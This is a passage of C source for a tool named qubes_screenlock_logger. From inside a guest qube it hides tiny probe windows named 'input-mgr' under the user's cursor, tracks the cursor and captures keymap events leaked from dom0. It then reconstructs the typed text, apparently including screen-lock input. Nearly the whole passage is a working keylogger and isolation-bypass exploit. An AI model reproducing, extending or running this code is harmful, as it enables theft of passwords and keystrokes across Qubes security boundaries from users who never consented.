    printf("  --no-flash        skip initial white flash and find cursor directly by finder sweep\n");
    printf("  --flash-ms MS     initial white flash map hold ms (default 35)\n");
    printf("  --miss-limit N    consecutive empty probe cycles before re-finding cursor (default 4)\n");
    printf("  --w N --h N       probe size (default 2x2 = 4 px on dom0)\n");
    printf("  --period MS       probe pulse period ms (default 14)\n");
    printf("  --hold-ms MS      mapped hold ms per pulse (default 7)\n");
    printf("  --dur SEC         total run seconds (default 0 = run forever until SIGINT/SIGTERM)\n");
    printf("  --pool-csv LIST   restrict logged keycodes to CSV list (default all 8..255)\n");
    printf("  --pid N           qubes-gui PID override (default auto-discover)\n");
    printf("  -h, --help        show help\n");
}

static void drain_q_events(SLCtx *ctx, uint32_t wid_filter, long long *km_cnt, long long *motion_cnt,
                           long long *enter_cnt, double *last_rx, double *last_ry, int *got_rel)
{
    QEv ev;
    while (q_pop_ev(&ev)) {
        if (ev.type == 1) {
            sl_handle_keymap(ev.kb, ev.te_ep, ctx);
            if (km_cnt) (*km_cnt)++;
        } else if (ev.type == 2) {
            if (wid_filter && ev.wid != wid_filter) continue;
            if (ev.kind == 0 && motion_cnt) (*motion_cnt)++;
            else if ((ev.kind == 1 || ev.kind == 3) && enter_cnt) (*enter_cnt)++;
            if (ev.kind == 0 || ev.kind == 1 || ev.kind == 3) {
                if (last_rx) *last_rx = ev.rx;
                if (last_ry) *last_ry = ev.ry;
                if (got_rel) *got_rel = 1;
            }
        }
    }
}

/* Synchronous probe verification while reader is paused: maps probe at (px, py) for a few pulses
 * and returns 1 only if keymaps actually arrive from EnterNotify under the cursor. */
static int sync_probe_verify(Display *dpy, Window probe, int px, int py, int pulses, RingTap *rt)
{
    long long total_km = 0;
    XMoveWindow(dpy, probe, px, py);
    XSync(dpy, 0);
    for (int i = 0; i < pulses && !g_sl_stop; i++) {
        ScanCtx dummy; memset(&dummy, 0, sizeof(dummy)); dummy.wid = probe;
        pulse_window(dpy, probe, 12, 12, rt, &dummy);
        total_km += g_pulse_km;
    }
    return total_km > 0 ? 1 : 0;
}

/* One ordered finder pass nearest hint position. Synchronous (reader paused).
 * Returns 1 and sets probe position (*out_px, *out_py) when verified on probe. */
static int finder_pass_sync(Display *dpy, Window finder, Window probe, int sw, int sh,
                            int hint_x, int hint_y, int w, int h,
                            int *out_px, int *out_py, int *new_cx, int *out_newcy, RingTap *rt)
{
    int tw = (sw + 3) / 4, th = (sh + 3) / 4;
    int order[16], gx_arr[16], gy_arr[16];
    for (int r = 0; r < 4; r++) {
        for (int c = 0; c < 4; c++) {
            int idx = r * 4 + c;
            gx_arr[idx] = c * tw; gy_arr[idx] = r * th;
            order[idx] = idx;
        }
    }
    for (int i = 1; i < 16; i++) {
        int v = order[i], j = i - 1;
        long long vx = gx_arr[v] + tw/2 - hint_x, vy = gy_arr[v] + th/2 - hint_y;
        long long vd2 = vx*vx + vy*vy;
        while (j >= 0) {
            long long ux = gx_arr[order[j]] + tw/2 - hint_x, uy = gy_arr[order[j]] + th/2 - hint_y;
            if (ux*ux + uy*uy <= vd2) break;
            order[j + 1] = order[j];
            j--;
        }
        order[j + 1] = v;
    }

    for (int oi = 0; oi < 16 && !g_sl_stop; oi++) {
        int idx = order[oi];
        int gx = gx_arr[idx], gy = gy_arr[idx];
        XMoveWindow(dpy, finder, gx, gy);
        XSync(dpy, 0);
        usleep(10000);

        ScanCtx sc; memset(&sc, 0, sizeof(sc)); sc.wid = finder;
        if (pulse_window(dpy, finder, 12, 18, rt, &sc) <= 0) continue;

        int fx_r = gx, fy_r = gy;
        double rx_out = sc.last_rx, ry_out = sc.last_ry;
        int need_x = (gx < 64);
        int need_y = (gy < 96);
        if (need_x || need_y) {
            XMoveWindow(dpy, finder, fx_r, fy_r); XSync(dpy, 0); usleep(12000);
            sync_ring_realign(rt);
            if (need_x) {
                double out_r = rx_out;
                if (refine_axis_pos(dpy, finder, (uint32_t)finder, 0, fx_r, fy_r, fx_r, fx_r + 120, rt, &fx_r, &out_r))
                    rx_out = out_r;
            }
            if (need_y) {
                double out_r = ry_out;
                if (refine_axis_pos(dpy, finder, (uint32_t)finder, 1, fx_r, fy_r, fy_r, fy_r + 260, rt, &fy_r, &out_r))
                    ry_out = out_r;
            }
        }

        int cx = fx_r + (int)(rx_out + 0.5);
        int cy = fy_r + (int)(ry_out + 0.5);
        int px = cx - w / 2, py = cy - h / 2;
        if (px < 0) px = 0;
        if (py < 0) py = 0;
        if (px + w > sw) px = sw - w;
        if (py + h > sh) py = sh - h;

        XUnmapWindow(dpy, finder); XSync(dpy, 0);
        sync_ring_realign(rt);
        if (sync_probe_verify(dpy, probe, px, py, 2, rt)) {
            *out_px = px; *out_py = py;
            *new_cx = px + w / 2; *out_newcy = py + h / 2;
            return 1;
        }
        sync_ring_realign(rt);
    }
    return 0;
}

/* Full recovery loop: optional one white flash first (initial acquisition only), then repeated
 * non-flash finder sweeps until cursor verified on probe, signal, or run deadline. Synchronous ring. */
static int recover_cursor_sync(Display *dpy, Window flash_win, Window finder, Window probe,
                               int fgx, int fgy, int flash_ms, int allow_flash,
                               int sw, int sh, int w, int h, int hint_x, int hint_y,
                               long long deadline_mus, int *out_px, int *out_py, int *out_cx, int *out_cy,
                               RingTap *rt)
{
    int flash_tried = 0;
    int cx_hint = hint_x, cy_hint = hint_y;
    while (!g_sl_stop) {
        if (deadline_mus > 0 && mus_now() >= deadline_mus) return 0;

        if (allow_flash && !flash_tried && flash_win != 0) {
            flash_tried = 1;
            sync_ring_realign(rt);
            ScanCtx sc; memset(&sc, 0, sizeof(sc)); sc.wid = flash_win;
            int nent = pulse_window(dpy, flash_win, flash_ms, 30, rt, &sc);
            if (nent > 0) {
                int cx = fgx + (int)(sc.last_rx + 0.5);
                int cy = fgy + (int)(sc.last_ry + 0.5);
                int px = cx - w / 2, py = cy - h / 2;
                if (px < 0) px = 0;
                if (py < 0) py = 0;
                if (px + w > sw) px = sw - w;
                if (py + h > sh) py = sh - h;
                sync_ring_realign(rt);
                if (sync_probe_verify(dpy, probe, px, py, 2, rt)) {
                    *out_px = px; *out_py = py;
                    *out_cx = px + w / 2; *out_cy = py + h / 2;
                    fprintf(stderr, "FLASH_HIT pos=(%d,%d) rel=(%.0f,%.0f)\n", cx, cy, sc.last_rx, sc.last_ry);
                    return 1;
                }
            }
            sync_ring_realign(rt);
        }

        if (finder_pass_sync(dpy, finder, probe, sw, sh, cx_hint, cy_hint, w, h,
                             out_px, out_py, out_cx, out_cy, rt)) {
            return 1;
        }
        usleep(60000);
    }
    return 0;
}

int main(int argc, char **argv)
{
    int fx = 300, fy = 300, w = 2, h = 2, period_ms = 14, hold_ms = 7;
    double dur_s = 0.0;
    int flash_ms = 35, pos_given = 0, use_flash = 1, miss_limit = 4;
    const char *pool_csv = NULL;
    pid_t pid_override = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "-h") || !strcmp(a, "--help")) { usage_sl(argv[0]); return 0; }
        if (!strcmp(a, "--pos") && i + 2 < argc) { fx = atoi(argv[i+1]); fy = atoi(argv[i+2]); pos_given = 1; i += 2; }
        else if (!strcmp(a, "--no-flash")) use_flash = 0;
        else if (!strcmp(a, "--flash-ms") && i + 1 < argc) flash_ms = atoi(argv[++i]);
        else if (!strcmp(a, "--miss-limit") && i + 1 < argc) miss_limit = atoi(argv[++i]);
        else if (!strcmp(a, "--w") && i + 1 < argc) w = atoi(argv[++i]);
        else if (!strcmp(a, "--h") && i + 1 < argc) h = atoi(argv[++i]);
        else if (!strcmp(a, "--period") && i + 1 < argc) period_ms = atoi(argv[++i]);
        else if (!strcmp(a, "--hold-ms") && i + 1 < argc) hold_ms = atoi(argv[++i]);
        else if (!strcmp(a, "--dur") && i + 1 < argc) dur_s = atof(argv[++i]);
        else if (!strcmp(a, "--pool-csv") && i + 1 < argc) pool_csv = argv[++i];
        else if (!strcmp(a, "--pid") && i + 1 < argc) pid_override = atoi(argv[++i]);
        else { fprintf(stderr, "qubes_screenlock_logger: unknown/bad option '%s'\n", a); usage_sl(argv[0]); return 2; }
    }

    if (is_dom0_host()) {
        fprintf(stderr, "qubes_screenlock_logger: refusing to run on dom0 (control_d capability present). Run inside a guest qube.\n");
        return 3;
    }
    if (w < 1 || h < 1 || period_ms < 5 || hold_ms < 1 || hold_ms >= period_ms || miss_limit < 1 || flash_ms < 1) {
        fprintf(stderr, "qubes_screenlock_logger: invalid size, timing (need 0 < hold < period), or miss-limit\n");
        return 2;
    }

    int pool[MAX_POOL]; int pool_n = 0;
    if (pool_csv) {
        char tmp[512]; snprintf(tmp, sizeof(tmp), "%s", pool_csv);
        for (char *p = strtok(tmp, ","); p && pool_n < MAX_POOL; p = strtok(NULL, ",")) {
            int kc = atoi(p);
            if (kc <= 0 || kc >= 256) { fprintf(stderr, "invalid keycode in --pool-csv: %s\n", p); return 2; }
            pool[pool_n++] = kc;
        }
    } else {
        for (int kc = 8; kc < 256; kc++) pool[pool_n++] = kc;
    }
    if (pool_n == 0) { fprintf(stderr, "empty pool\n"); return 2; }

    struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = sl_sig;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGINT, &sa, NULL); sigaction(SIGTERM, &sa, NULL); sigaction(SIGHUP, &sa, NULL);

    int ri = ring_tap_init(&rt, pid_override);
    if (ri != 0) return ri;

    Display *dpy = XOpenDisplay(NULL);
    if (!dpy) {
        fprintf(stderr, "qubes_screenlock_logger: XOpenDisplay failed (set DISPLAY in guest)\n");
        return 3;
    }
    Window root = XDefaultRootWindow(dpy);
    int sw = XDisplayWidth(dpy, XDefaultScreen(dpy));
    int sh = XDisplayHeight(dpy, XDefaultScreen(dpy));
    if (sw <= 0) sw = 1280;
    if (sh <= 0) sh = 800;

    LocalXA xa; memset(&xa, 0, sizeof(xa));
    xa.bg_pixel = 0; xa.override_redirect = 1;
    Window win = XCreateWindow(dpy, root, fx, fy, (unsigned)w, (unsigned)h, 0, 0,
                               INPUT_OUTPUT_CLASS, NULL, CW_BACK_PIXEL | CW_OVERRIDE_REDIRECT, &xa);
    if (!win) { fprintf(stderr, "XCreateWindow probe failed\n"); XCloseDisplay(dpy); return 3; }
    XStoreName(dpy, win, "input-mgr");

    int tw = (sw + 3) / 4, th = (sh + 3) / 4;
    Window finder = XCreateWindow(dpy, root, 0, 0, (unsigned)tw, (unsigned)th, 0, 0,
                                  INPUT_OUTPUT_CLASS, NULL, CW_BACK_PIXEL | CW_OVERRIDE_REDIRECT, &xa);
    if (!finder) { fprintf(stderr, "XCreateWindow finder failed\n"); XDestroyWindow(dpy, win); XCloseDisplay(dpy); return 3; }
    XStoreName(dpy, finder, "input-mgr");

    int flash_fw = (sw * 85) / 100;
    int flash_fh = (int)((((long long)sw * sh) * 74 / 100) / flash_fw);
    if (flash_fh > sh - 100) flash_fh = sh - 100;
    if (flash_fh < 100) flash_fh = sh / 2;
    int fgx = 32, fgy = 48;
    if (fgx + flash_fw > sw) fgx = 0;
    if (fgy + flash_fh > sh) fgy = 0;
    Window flash_win = 0;
    if (use_flash) {
        LocalXA xaf; memset(&xaf, 0, sizeof(xaf));
        xaf.bg_pixel = 0xffffffUL; xaf.override_redirect = 1;
        flash_win = XCreateWindow(dpy, root, fgx, fgy, (unsigned)flash_fw, (unsigned)flash_fh, 0, 0,
                                  INPUT_OUTPUT_CLASS, NULL, CW_BACK_PIXEL | CW_OVERRIDE_REDIRECT, &xaf);
        if (flash_win) XStoreName(dpy, flash_win, "input-mgr");
    }

    XSync(dpy, 0);
    usleep(100000);

    XMapWindow(dpy, win); XSync(dpy, 0); usleep(40000);
    XUnmapWindow(dpy, win); XSync(dpy, 0); usleep(20000);
    sync_ring_realign(&rt);

    SLCtx ctx; memset(&ctx, 0, sizeof(ctx));
    memcpy(ctx.pool, pool, sizeof(pool)); ctx.pool_n = pool_n;
    g_pulse_kctx = &ctx;

    g_stop = 0;
    g_reader_pause = 0;
    g_reader_off_us = 1000;
    g_probe_xid = 0;
    pthread_t tid;
    int tid_live = 0;
    if (pthread_create(&tid, NULL, reader_thread_main, NULL) != 0) {
        fprintf(stderr, "qubes_screenlock_logger: pthread_create failed\n");
        XDestroyWindow(dpy, win); XDestroyWindow(dpy, finder); XCloseDisplay(dpy); return 3;
    }
    tid_live = 1;

    fprintf(stderr, "ACTIVE_START %lld mode=continuous-track size=%dx%d period=%dms hold=%dms miss_limit=%d pool_n=%d dur_s=%.1f\n",
            eus_now(), w, h, period_ms, hold_ms, miss_limit, pool_n, dur_s);
    fflush(stderr);

    long long m0 = mus_now();
    long long run_deadline = dur_s > 0 ? m0 + (long long)(dur_s * 1e6) : 0;
    long long period_us = (long long)period_ms * 1000LL;
    long long hold_us = (long long)hold_ms * 1000LL;
    long long cycles = 0, reacquires = 0, losses = 0;
    int have_pos = pos_given ? 1 : 0;
    int cur_px = fx, cur_py = fy;
    int hint_cx = fx + w / 2, hint_cy = fy + h / 2;
    int misses = 0;

    while (!g_sl_stop) {
        if (run_deadline > 0 && mus_now() >= run_deadline) break;

        if (!have_pos) {
            g_reader_pause = 1;
            if (tid_live) { pthread_join(tid, NULL); tid_live = 0; }
            usleep(10000);
            sync_ring_realign(&rt);

            int out_px = cur_px, out_py = cur_py, out_cx = hint_cx, out_cy = hint_cy;
            int allow_flash = use_flash && (reacquires == 0) && (flash_win != 0);
            int ok = recover_cursor_sync(dpy, flash_win, finder, win, fgx, fgy, flash_ms,
                                         allow_flash, sw, sh, w, h, hint_cx, hint_cy,
                                         run_deadline, &out_px, &out_py, &out_cx, &out_cy, &rt);
            XUnmapWindow(dpy, finder); XUnmapWindow(dpy, flash_win); XUnmapWindow(dpy, win);
            XSync(dpy, 0);
            usleep(15000);
            sync_ring_realign(&rt);
            while (q_pop_ev(&(QEv){0})) {}

            if (!ok || g_sl_stop || (run_deadline > 0 && mus_now() >= run_deadline)) break;

            cur_px = out_px; cur_py = out_py;
            hint_cx = out_cx; hint_cy = out_cy;
            XMoveWindow(dpy, win, cur_px, cur_py);
            XSync(dpy, 0);

            g_reader_pause = 0;
            if (pthread_create(&tid, NULL, reader_thread_main, NULL) != 0) {
                fprintf(stderr, "qubes_screenlock_logger: reader restart failed\n");
                break;
            }
            tid_live = 1;
            have_pos = 1;
            misses = 0;
            reacquires++;
            fprintf(stderr, "TRACK_LOCKED %lld n=%lld cursor=(%d,%d) probe=(%d,%d) reacquires=%lld\n",
                    eus_now(), reacquires, hint_cx, hint_cy, cur_px, cur_py, reacquires);
            fflush(stderr);
            continue;
        }

        XMoveWindow(dpy, win, cur_px, cur_py);
        XMapWindow(dpy, win);
        XSync(dpy, 0);
        long long tm = mus_now();
        long long next_p = tm + period_us;
        long long tu = tm + hold_us;

        long long km_cyc = 0, motion_cyc = 0, enter_cyc = 0;
        double last_rx = 0, last_ry = 0;
        int got_rel = 0;

        while (!g_sl_stop && mus_now() < tu) {
            drain_q_events(&ctx, (uint32_t)win, &km_cyc, &motion_cyc, &enter_cyc, &last_rx, &last_ry, &got_rel);
            usleep(150);
        }
        drain_q_events(&ctx, (uint32_t)win, &km_cyc, &motion_cyc, &enter_cyc, &last_rx, &last_ry, &got_rel);
        XUnmapWindow(dpy, win);
        XSync(dpy, 0);
        cycles++;

        while (!g_sl_stop && mus_now() < next_p) {
            drain_q_events(&ctx, (uint32_t)win, &km_cyc, &motion_cyc, &enter_cyc, &last_rx, &last_ry, &got_rel);
            usleep(150);
        }
        drain_q_events(&ctx, (uint32_t)win, &km_cyc, &motion_cyc, &enter_cyc, &last_rx, &last_ry, &got_rel);

        if (got_rel) {
            int est_x = cur_px + (int)(last_rx + 0.5);
            int est_y = cur_py + (int)(last_ry + 0.5);
            if (est_x >= 0 && est_x < sw && est_y >= 0 && est_y < sh) { hint_cx = est_x; hint_cy = est_y; }
        }

        if (km_cyc > 0 || motion_cyc > 0 || enter_cyc > 0) {
            misses = 0;
            if (got_rel && w >= 2 && h >= 2) {
                int npx = cur_px + (int)(last_rx + 0.5) - w / 2;
                int npy = cur_py + (int)(last_ry + 0.5) - h / 2;
                if (npx >= 0 && npx + w <= sw && npy >= 0 && npy + h <= sh) {
                    cur_px = npx; cur_py = npy;
                }
            }
        } else {
            misses++;
            if (misses >= miss_limit) {
                misses = 0;
                have_pos = 0;
                losses++;
                fprintf(stderr, "CURSOR_LOST %lld n=%lld last_cursor=(%d,%d) total_reacquires=%lld\n",
                        eus_now(), losses, hint_cx, hint_cy, reacquires);
                fflush(stderr);
            }
        }
    }

    if (tid_live) { g_stop = 1; pthread_join(tid, NULL); tid_live = 0; }
    drain_q_events(&ctx, 0, NULL, NULL, NULL, NULL, NULL, NULL);

    fprintf(stderr, "ACTIVE_END %lld\n", eus_now());
    XUnmapWindow(dpy, win);
    XUnmapWindow(dpy, finder);
    if (flash_win) XUnmapWindow(dpy, flash_win);
    XDestroyWindow(dpy, win);
    XDestroyWindow(dpy, finder);
    if (flash_win) XDestroyWindow(dpy, flash_win);
    XSync(dpy, 0);
    XCloseDisplay(dpy);

    fprintf(stderr, "SUMMARY cycles=%lld reacquires=%lld losses=%lld keymap_msgs=%lld km_nonzero=%lld key_lines=%lld ring_overruns=%lld desyncs=%lld\n",
            cycles, reacquires, losses, ctx.km_seen, ctx.km_nonzero, ctx.key_lines, rt.ring_overruns, rt.desyncs);
    fprintf(stderr, "RECON_TEXT \"");
    for (size_t i = 0; i < ctx.recon_len; i++) {
        char ch = ctx.recon[i];
        if (ch == '\n') fprintf(stderr, "\\n");
        else if (ch == '\t') fprintf(stderr, "\\t");
        else if (ch == '"' || ch == '\\') fprintf(stderr, "\\%c", ch);
        else fputc(ch, stderr);
    }
    fprintf(stderr, "\"\n");
    fflush(stderr);
    free(rt.ring); free(rt.sbuf);
    return 0;
}
